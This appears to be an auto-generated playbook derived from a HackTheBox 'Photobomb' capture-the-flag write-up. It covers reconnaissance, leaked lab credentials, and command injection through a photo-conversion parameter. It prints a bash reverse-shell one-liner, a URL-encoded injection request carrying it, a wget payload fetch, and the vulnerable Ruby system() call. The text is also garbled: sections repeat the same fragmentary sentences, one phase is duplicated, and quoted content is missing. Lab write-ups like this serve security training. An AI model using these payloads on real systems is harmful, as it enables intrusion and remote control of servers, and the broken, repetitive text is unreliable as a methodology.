# Reconnaissance

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E15E0A03EEDE1521`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/HackTheBox/Photobomb/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Photobomb/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** CTFs
**Difficulty:** 

## Description

nmap -sC -sV {target_ip} We can see that the page includes a file called photobomb.js with the following source: We can guess that the text in the link is a set of gredentials: pH0t0:b0Mb! These credentials work for logging in to /printer

## Concept

nmap -sC -sV {target_ip} We can see that the page includes a file called photobomb.js with the following source: We can guess that the text in the link is a set of gredentials: pH0t0:b0Mb! These credentials work for logging in to /printer

## Objective

Reproduce the documented solution for Reconnaissance and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- BurpSuite
- Command Injection
- Command Injection (command 2)

## Tools

nmap, burpsuite, wget, netcat, python, file

## Phases

### analysis: nmap

nmap -sC -sV {target_ip} We can see that the page includes a file called photobomb.js with the following source: We can guess that the text in the link is a set of gredentials: pH0t0:b0Mb! These credentials work for logging in to /printer

```js
function init() {
  // Jameson: pre-populate creds for tech support as they keep forgetting them and emailing me
  if (document.cookie.match(/^(.*;)?\s*isPhotoBombTechSupport\s*=\s*[^;]+(.*)?$/)) {
    document.getElementsByClassName('creds')[0].setAttribute('href','http://pH0t0:b0Mb!@photobomb.htb/printer');
  }
}
window.onload = init;
```

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://photobomb.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### analysis: BurpSuite

We can intercept the requests made by the site when we download a photo in burpsuite. Here is an example: It looks like we are converting a photo to another filetype and/or dimension when downloading. Thus, I'm assuming we might be able to inject commands if the params from the requests are being placed straight into the command running on the server.

Documented artifact:
POST /printer HTTP/1.1
Host: photobomb.htb
Content-Length: 96
Cache-Control: max-age=0
Authorization: Basic cEgwdDA6YjBNYiE=
Upgrade-Insecure-Requests: 1
Origin: http://photobomb.htb
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Referer: http://photobomb.htb/printer
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9,zh-CN;q=0.8,zh;q=0.7
Connection: close

photo=calvin-craig-T3M72YMf2oc-unsplash.jpg&filetype=jpg&dimensions=3000x2000

### exploitation: Command Injection

I tried injecting commands into all 3 parameters, and it appeared that the filetype param was injectable. This command allows for a reverse shell: sh -i >& /dev/tcp/{target_ip}/4444 0>&1 Thus, I url-encoded it and placed it into the filetype param following a semi-colon This was the request I tried: Unfortunately, this didn't work - presumably due to all of the special characters in the command. Thus, I tried to instead upload a file with the reverse shell and run wget {target_ip}:8000/revshell.

Documented artifact:
POST /printer HTTP/1.1
Host: photobomb.htb
Content-Length: 96
Cache-Control: max-age=0
Authorization: Basic cEgwdDA6YjBNYiE=
Upgrade-Insecure-Requests: 1
Origin: http://photobomb.htb
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Referer: http://photobomb.htb/printer
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9,zh-CN;q=0.8,zh;q=0.7
Connection: close

photo=calvin-craig-T3M72YMf2oc-unsplash.jpg&filetype=jpg%3bsh+-i+>%26+/dev/tcp/{target_ip}/4444+0>%261&dimensions=3000x2000

### exploitation: Command Injection (command 2)

I tried injecting commands into all 3 parameters, and it appeared that the filetype param was injectable. This command allows for a reverse shell: sh -i >& /dev/tcp/{target_ip}/4444 0>&1 Thus, I url-encoded it and placed it into the filetype param following a semi-colon This was the request I tried: Unfortunately, this didn't work - presumably due to all of the special characters in the command. Thus, I tried to instead upload a file with the reverse shell and run wget {target_ip}:8000/revshell.

```ruby
filename = photo.sub('.jpg', '') + '_' + dimensions + '.' + filetype
  response['Content-Disposition'] = "attachment; filename=#{filename}"

  if !File.exists?('resized_images/' + filename)
    command = 'convert source_images/' + photo + ' -resize ' + dimensions + ' resized_images/' + filename
    puts "Executing: #{command}"
    system(command)
  else
    puts "File already exists."
  end
```

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/HackTheBox/Photobomb/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/HackTheBox/Photobomb/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
